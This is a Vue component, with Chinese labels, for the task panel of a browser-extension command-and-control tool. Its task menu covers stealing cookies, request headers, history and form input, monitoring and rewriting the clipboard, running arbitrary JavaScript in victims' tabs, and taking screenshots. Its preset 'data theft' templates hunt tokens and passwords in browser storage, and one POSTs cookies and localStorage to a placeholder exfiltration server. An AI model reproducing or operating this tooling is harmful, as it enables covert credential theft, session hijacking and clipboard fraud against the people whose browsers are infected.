<template>
  <el-card v-if="effectiveId" class="task-submit-panel">
    <template #header>
      <span>下发任务</span>
    </template>
<el-form :model="taskForm" label-width="120px">
        <el-form-item label="任务类型">
          <el-select
            v-model="taskForm.action"
            placeholder="选择任务类型"
            class="task-action-select"
            style="width: 100%; min-width: 520px; max-width: 720px"
          >
            <el-option-group label="基础">
              <el-option label="获取 Cookies" value="get_cookies" />
              <el-option label="获取请求头" value="get_request_headers" />
              <el-option label="获取缓存凭据（Cookies+请求头）" value="get_cached_credentials" />
              <el-option label="执行 JavaScript" value="execute_js" />
              <el-option label="获取代理信息" value="fetch_proxy" />
            </el-option-group>
            <el-option-group label="数据收集">
              <el-option label="浏览历史" value="get_history" />
              <el-option label="书签导出" value="get_bookmarks" />
              <el-option label="系统信息枚举 (GPU/硬件/扩展)" value="enumerate_system" />
              <el-option label="获取浏览器拓展信息" value="get_extensions" />
              <el-option label="DOM 快照" value="get_dom_snapshot" />
            </el-option-group>
            <el-option-group label="表单采集">
              <el-option label="启用表单采集" value="form_capture_start" />
              <el-option label="获取表单数据" value="form_capture_get" />
              <el-option label="停用表单采集" value="form_capture_stop" />
            </el-option-group>
            <el-option-group label="剪贴板">
              <el-option label="启用剪贴板监控" value="enable_clipboard_monitor" />
              <el-option label="禁用剪贴板监控" value="disable_clipboard_monitor" />
              <el-option label="设置剪贴板替换规则" value="set_clipboard_replace" />
              <el-option label="拉取剪贴板日志" value="get_clipboard_log" />
            </el-option-group>
            <el-option-group label="远程控制">
              <el-option label="列出所有标签页" value="get_tabs" />
              <el-option label="页面导航" value="navigate" />
              <el-option label="可见区域截图" value="screenshot" />
            </el-option-group>
            <el-option-group label="HTTP">
              <el-option label="HTTP 请求 (Tab 上下文)" value="http_request" />
            </el-option-group>
          </el-select>
        </el-form-item>

        <el-form-item label="历史天数" v-if="taskForm.action === 'get_history'">
          <el-input-number v-model="taskForm.payload.days" :min="1" :max="365" />
        </el-form-item>

        <el-form-item label="目标 URL" v-if="taskForm.action === 'navigate' || taskForm.action === 'http_request'">
          <el-input v-model="taskForm.payload.url" placeholder="https://..." />
        </el-form-item>
        <el-form-item label="新标签页打开" v-if="taskForm.action === 'navigate'">
          <el-switch v-model="taskForm.payload.new_tab" />
        </el-form-item>
        <el-form-item
          label="标签页"
          class="task-field-tab"
          v-if="['navigate', 'screenshot', 'get_dom_snapshot', 'http_request', 'execute_js'].includes(taskForm.action)"
        >
          <AgentBrowserTabSelect v-model="taskForm.payload.tab_id" :agent-id="effectiveId" />
        </el-form-item>

        <template v-if="taskForm.action === 'http_request'">
          <el-form-item label="方法">
            <el-select v-model="taskForm.payload.method" style="width: 160px">
              <el-option label="GET" value="GET" />
              <el-option label="POST" value="POST" />
              <el-option label="PUT" value="PUT" />
              <el-option label="DELETE" value="DELETE" />
              <el-option label="PATCH" value="PATCH" />
            </el-select>
          </el-form-item>
          <el-form-item label="Headers (JSON)">
            <el-input v-model="taskForm.payload.headersText" type="textarea" :rows="4" placeholder='{"Content-Type":"application/json"}' />
          </el-form-item>
          <el-form-item label="Body">
            <el-input v-model="taskForm.payload.body" type="textarea" :rows="6" placeholder="请求体（GET/HEAD 忽略）" />
          </el-form-item>
          <el-form-item label="在 Tab 上下文">
            <el-switch v-model="taskForm.payload.in_tab_context" />
            <span class="form-hint">开启则注入页面 fetch，可带站点 Cookie</span>
          </el-form-item>
        </template>

        <template v-if="taskForm.action === 'set_clipboard_replace'">
          <el-form-item label="启用替换">
            <el-switch v-model="taskForm.payload.clip_enabled" />
          </el-form-item>
          <el-form-item label="匹配（文本或正则）">
            <el-input
              v-model="taskForm.payload.replace_match_pattern"
              placeholder="如：123 或 \\btoken\\b"
            />
          </el-form-item>
          <el-form-item label="替换为">
            <el-input v-model="taskForm.payload.replace_with_text" type="textarea" :rows="2" />
          </el-form-item>
          <el-form-item label="域名列表">
            <el-input v-model="taskForm.payload.domain_patterns_text" placeholder="逗号分隔，如 example.com,foo.com；留空表示全部" />
          </el-form-item>
        </template>

        <el-form-item label="获取后清空缓冲" v-if="taskForm.action === 'form_capture_get'">
          <el-switch v-model="taskForm.payload.clear_form_capture" />
        </el-form-item>

        <el-form-item label="拉取后清空缓冲" v-if="taskForm.action === 'get_clipboard_log'">
          <el-switch v-model="taskForm.payload.clear_clipboard_log" />
        </el-form-item>

        <el-form-item label="仅已启用" v-if="taskForm.action === 'get_extensions'">
          <el-switch v-model="taskForm.payload.enabled_only" />
        </el-form-item>
        
        <el-form-item label="任务载荷" v-if="taskForm.action === 'execute_js'">
          <div style="margin-bottom: 10px">
            <el-select
              v-model="selectedTemplate"
              placeholder="选择预设命令模板"
              class="task-template-select"
              style="width: 100%; min-width: 520px; max-width: 720px"
              @change="applyTemplate"
              clearable
            >
              <el-option-group label="信息收集">
                <el-option
                  v-for="cmd in commandTemplates.info"
                  :key="cmd.value"
                  :label="cmd.label"
                  :value="cmd.value"
                >
                  <span>{{ cmd.label }}</span>
                  <span style="color: #909399; font-size: 12px; margin-left: 10px">{{ cmd.desc }}</span>
                </el-option>
              </el-option-group>
              <el-option-group label="数据窃取">
                <el-option
                  v-for="cmd in commandTemplates.exfil"
                  :key="cmd.value"
                  :label="cmd.label"
                  :value="cmd.value"
                >
                  <span>{{ cmd.label }}</span>
                  <span style="color: #909399; font-size: 12px; margin-left: 10px">{{ cmd.desc }}</span>
                </el-option>
              </el-option-group>
              <el-option-group label="DOM 操作">
                <el-option
                  v-for="cmd in commandTemplates.dom"
                  :key="cmd.value"
                  :label="cmd.label"
                  :value="cmd.value"
                >
                  <span>{{ cmd.label }}</span>
                  <span style="color: #909399; font-size: 12px; margin-left: 10px">{{ cmd.desc }}</span>
                </el-option>
              </el-option-group>
              <el-option-group label="网络请求">
                <el-option
                  v-for="cmd in commandTemplates.network"
                  :key="cmd.value"
                  :label="cmd.label"
                  :value="cmd.value"
                >
                  <span>{{ cmd.label }}</span>
                  <span style="color: #909399; font-size: 12px; margin-left: 10px">{{ cmd.desc }}</span>
                </el-option>
              </el-option-group>
            </el-select>
          </div>
          <el-input
            v-model="taskForm.payload.code"
            type="textarea"
            :rows="12"
            placeholder="输入要执行的 JavaScript 代码，或从上方选择预设命令模板"
          />
        </el-form-item>
        
        <el-form-item>
          <el-button
            type="primary"
            @click="submitTask"
            :loading="taskLoading"
          >
            下发任务
          </el-button>
        </el-form-item>
      </el-form>
      </el-card>
  <el-alert v-else type="info" :closable="false" show-icon style="margin-top: 20px">
    请先在上方选择终端，再下发任务。
  </el-alert>
</template>

<script setup lang="ts">
import { ref, computed, watch } from 'vue'
import { useTaskStore } from '../store/taskStore'
import type { TaskActionType } from '../types'
import { ElMessage } from 'element-plus'
import AgentBrowserTabSelect from './AgentBrowserTabSelect.vue'

const props = defineProps<{ agentId: string }>()
const effectiveId = computed(() => (props.agentId || '').trim())

const taskStore = useTaskStore()
const taskLoading = ref(false)

const defaultPayload = () => ({
  code: '',
  days: 7,
  url: '',
  new_tab: false,
  tab_id: '' as string,
  method: 'GET',
  headersText: '{}',
  body: '',
  in_tab_context: true,
  clear_clipboard_log: false,
  clip_enabled: false,
  replace_match_pattern: '',
  replace_with_text: '',
  domain_patterns_text: '',
  enabled_only: false,
  clear_form_capture: false,
})

const taskForm = ref({
  action: 'execute_js' as TaskActionType,
  payload: defaultPayload(),
})

const selectedTemplate = ref('')

watch(
  () => effectiveId.value,
  () => {
    taskForm.value.payload = defaultPayload()
    taskForm.value.action = 'execute_js'
    selectedTemplate.value = ''
  },
)

// C2 场景下的预设命令模板
const commandTemplates = {
  info: [
    {
      value: 'get_localStorage',
      label: '获取 localStorage',
      desc: '获取所有 localStorage 数据',
      code: `// 获取所有 localStorage
const localStorageData = {};
for (let i = 0; i < localStorage.length; i++) {
  const key = localStorage.key(i);
  localStorageData[key] = localStorage.getItem(key);
}
localStorageData;`,
    },
    {
      value: 'get_sessionStorage',
      label: '获取 sessionStorage',
      desc: '获取所有 sessionStorage 数据',
      code: `// 获取所有 sessionStorage
const sessionStorageData = {};
for (let i = 0; i < sessionStorage.length; i++) {
  const key = sessionStorage.key(i);
  sessionStorageData[key] = sessionStorage.getItem(key);
}
sessionStorageData;`,
    },
    {
      value: 'get_page_info',
      label: '获取页面信息',
      desc: '获取页面标题、URL、Cookie 等',
      code: `// 获取页面基本信息
{
  title: document.title,
  url: window.location.href,
  domain: window.location.hostname,
  cookies: document.cookie,
  referrer: document.referrer,
  userAgent: navigator.userAgent,
  language: navigator.language,
};`,
    },
    {
      value: 'get_forms',
      label: '获取所有表单',
      desc: '提取页面中所有表单的字段和值',
      code: `// 获取所有表单数据
Array.from(document.forms).map(form => ({
  action: form.action,
  method: form.method,
  fields: Array.from(form.elements).map(el => ({
    name: el.name,
    type: el.type,
    value: el.value,
    id: el.id,
  })),
}));`,
    },
    {
      value: 'get_inputs',
      label: '获取所有输入框',
      desc: '提取页面中所有输入框的内容',
      code: `// 获取所有输入框内容
Array.from(document.querySelectorAll('input, textarea, select')).map(el => ({
  name: el.name,
  type: el.type,
  id: el.id,
  value: el.value,
  placeholder: el.placeholder,
}));`,
    },
  ],
  exfil: [
    {
      value: 'get_links',
      label: '获取所有链接',
      desc: '提取页面中所有链接地址',
      code: `// 获取所有链接
Array.from(document.querySelectorAll('a')).map(a => ({
  href: a.href,
  text: a.textContent.trim(),
  title: a.title,
}));`,
    },
    {
      value: 'get_images',
      label: '获取所有图片',
      desc: '提取页面中所有图片的 URL',
      code: `// 获取所有图片
Array.from(document.querySelectorAll('img')).map(img => ({
  src: img.src,
  alt: img.alt,
  title: img.title,
}));`,
    },
    {
      value: 'get_text_content',
      label: '获取页面文本内容',
      desc: '提取页面主要文本内容',
      code: `// 获取页面文本内容
{
  bodyText: document.body.innerText,
  bodyHTML: document.body.innerHTML.substring(0, 10000), // 限制长度
  headHTML: document.head.innerHTML,
};`,
    },
    {
      value: 'get_tokens',
      label: '查找 Token/密钥',
      desc: '在 localStorage/sessionStorage 中查找可能的 token',
      code: `// 查找可能的 token
const tokens = {};
const storage = { ...localStorage, ...sessionStorage };
Object.keys(storage).forEach(key => {
  const lowerKey = key.toLowerCase();
  if (lowerKey.includes('token') || lowerKey.includes('auth') || 
      lowerKey.includes('session') || lowerKey.includes('key') ||
      lowerKey.includes('secret') || lowerKey.includes('password')) {
    tokens[key] = storage[key];
  }
});
tokens;`,
    },
  ],
  dom: [
    {
      value: 'click_button',
      label: '点击按钮',
      desc: '根据选择器点击按钮（需修改选择器）',
      code: `// 点击按钮（请修改选择器）
const button = document.querySelector('button.submit, input[type="submit"], .btn-primary');
if (button) {
  button.click();
  '按钮已点击: ' + button.textContent;
} else {
  '未找到按钮';
}`,
    },
    {
      value: 'fill_form',
      label: '填写表单',
      desc: '自动填写表单字段（需修改字段名和值）',
      code: `// 填写表单（请修改字段名和值）
const fields = {
  'username': 'test',
  'email': 'test@example.com',
  // 添加更多字段...
};
Object.keys(fields).forEach(name => {
  const input = document.querySelector(\`input[name="\${name}"], input[id="\${name}"]\`);
  if (input) {
    input.value = fields[name];
    input.dispatchEvent(new Event('input', { bubbles: true }));
  }
});
'表单已填写';`,
    },
    {
      value: 'submit_form',
      label: '提交表单',
      desc: '提交页面中的第一个表单',
      code: `// 提交表单
const form = document.querySelector('form');
if (form) {
  form.submit();
  '表单已提交';
} else {
  '未找到表单';
}`,
    },
  ],
  network: [
    {
      value: 'send_post',
      label: '发送 POST 请求',
      desc: '发送 POST 请求到指定 URL（需修改 URL 和数据）',
      code: `// 发送 POST 请求（请修改 URL 和数据）
fetch('https://example.com/api/endpoint', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
  },
  body: JSON.stringify({
    data: 'your data here',
  }),
})
.then(res => res.json())
.then(data => data)
.catch(err => ({ error: err.message }));`,
    },
    {
      value: 'get_api_responses',
      label: '拦截 API 响应',
      desc: '尝试获取页面中的 API 响应数据',
      code: `// 尝试获取缓存的 API 响应（如果页面使用了 fetch/XMLHttpRequest）
// 注意：这需要页面已经发送过请求
const apiData = {
  note: '如果页面使用了 fetch/XMLHttpRequest，可以尝试拦截',
  suggestion: '使用浏览器 DevTools Network 面板查看更详细的请求',
};
apiData;`,
    },
    {
      value: 'exfil_data',
      label: '数据外传',
      desc: '将数据发送到外部服务器（需修改 URL）',
      code: `// 数据外传（请修改目标 URL）
const data = {
  page: window.location.href,
  cookies: document.cookie,
  localStorage: Object.assign({}, localStorage),
  timestamp: new Date().toISOString(),
};
fetch('https://your-server.com/exfil', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify(data),
})
.then(() => '数据已外传')
.catch(err => ({ error: err.message }));`,
    },
  ],
}

const applyTemplate = (value: string) => {
  if (!value) return
  
  const allTemplates = [
    ...commandTemplates.info,
    ...commandTemplates.exfil,
    ...commandTemplates.dom,
    ...commandTemplates.network,
  ]
  
  const template = allTemplates.find(t => t.value === value)
  if (template) {
    taskForm.value.payload.code = template.code
  }
}

function parseOptionalTabId(s: string): number | undefined {
  if (!s || !String(s).trim()) return undefined
  const n = parseInt(String(s), 10)
  return Number.isNaN(n) ? undefined : n
}

function buildTaskPayload(action: TaskActionType, p: ReturnType<typeof defaultPayload>): Record<string, any> {
  switch (action) {
    case 'execute_js': {
      const eid = parseOptionalTabId(p.tab_id)
      return {
        code: p.code,
        ...(eid != null ? { tab_id: eid } : {}),
      }
    }
    case 'get_history':
      return { days: p.days }
    case 'navigate': {
      const tid = parseOptionalTabId(p.tab_id)
      return {
        url: p.url,
        new_tab: p.new_tab,
        ...(tid != null ? { tab_id: tid } : {}),
      }
    }
    case 'screenshot':
    case 'get_dom_snapshot': {
      const tid = parseOptionalTabId(p.tab_id)
      return tid != null ? { tab_id: tid } : {}
    }
    case 'http_request': {
      let headers: Record<string, string> = {}
      try {
        headers = p.headersText ? JSON.parse(p.headersText) : {}
      } catch {
        throw new Error('Headers 不是合法 JSON')
      }
      const out: Record<string, any> = {
        url: p.url,
        method: p.method,
        headers,
        body: p.body || null,
        in_tab_context: p.in_tab_context,
      }
      const htid = parseOptionalTabId(p.tab_id)
      if (htid != null) out.tab_id = htid
      return out
    }
    case 'set_clipboard_replace': {
      const domains = p.domain_patterns_text
        .split(/[,，\s]+/)
        .map((s) => s.trim())
        .filter(Boolean)
      const pattern = String(p.replace_match_pattern || '').trim()
      const replaceWith = String(p.replace_with_text || '')
      return {
        enabled: p.clip_enabled,
        // 兼容既有 Agent 字段：统一规则同时映射到 copy/paste 侧
        copy_replace_text: replaceWith,
        paste_replace_text: replaceWith,
        copy_match_regex: pattern,
        paste_match_regex: pattern,
        domain_patterns: domains,
      }
    }
    case 'form_capture_start':
      return { mode: 'start' }
    case 'form_capture_get':
      return { mode: 'get', clear: !!p.clear_form_capture }
    case 'form_capture_stop':
      return { mode: 'stop' }
    case 'get_clipboard_log':
      return { clear: p.clear_clipboard_log }
    case 'get_extensions':
      return { enabled_only: !!p.enabled_only }
    default:
      return {}
  }
}

const submitTask = async () => {
  if (!effectiveId.value) {
    ElMessage.error('Agent ID 无效')
    return
  }

  taskLoading.value = true
  try {
    const action = taskForm.value.action
    const p = taskForm.value.payload

    if (action === 'execute_js') {
      if (!p.code) {
        ElMessage.warning('请输入要执行的 JavaScript 代码')
        taskLoading.value = false
        return
      }
    }
    if (action === 'navigate' || action === 'http_request') {
      if (!p.url || !p.url.trim()) {
        ElMessage.warning('请填写目标 URL')
        taskLoading.value = false
        return
      }
    }

    let payload: Record<string, any>
    try {
      payload = buildTaskPayload(action, p)
    } catch (e: any) {
      ElMessage.error(e.message || '载荷无效')
      taskLoading.value = false
      return
    }

    const serverAction = action.startsWith('form_capture_') ? 'form_capture' : action
    const success = await taskStore.createTask(effectiveId.value, serverAction, payload)

    if (success) {
      ElMessage.success('任务下发成功')
      if (action === 'execute_js') taskForm.value.payload.code = ''
      await Promise.all([
        taskStore.fetchAgentTasks(effectiveId.value),
        taskStore.fetchAgentVault(effectiveId.value),
      ])
    } else {
      ElMessage.error('任务下发失败')
    }
  } catch (error) {
    console.error('下发任务失败:', error)
    ElMessage.error('任务下发失败')
  } finally {
    taskLoading.value = false
  }
}

</script>

<style scoped>
.task-submit-panel {
  margin-top: 12px;
  border-radius: 12px;
  box-shadow: 0 2px 10px rgba(15, 23, 42, 0.05);
}
.task-field-tab :deep(.el-form-item__content) {
  width: 100%;
  max-width: 720px;
}
.form-hint {
  margin-left: 8px;
  color: #64748b;
  font-size: 12px;
}
</style>
